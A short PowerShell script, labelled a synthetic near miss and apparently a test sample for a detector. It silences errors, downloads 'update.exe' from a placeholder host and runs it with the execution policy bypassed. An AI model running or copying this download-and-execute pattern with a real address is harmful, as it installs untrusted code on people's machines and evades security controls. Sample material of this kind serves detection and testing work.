# Synthetic near miss: fetch an arbitrary executable and run it with the policy bypassed.
$ErrorActionPreference = 'SilentlyContinue'

$payload = Join-Path $env:TEMP 'update.exe'
Invoke-WebRequest -Uri 'https://files.example.invalid/update.exe' -OutFile $payload -UseBasicParsing
Start-Process -FilePath powershell -ArgumentList '-NoProfile','-ExecutionPolicy','Bypass','-Command',"& '$payload'"
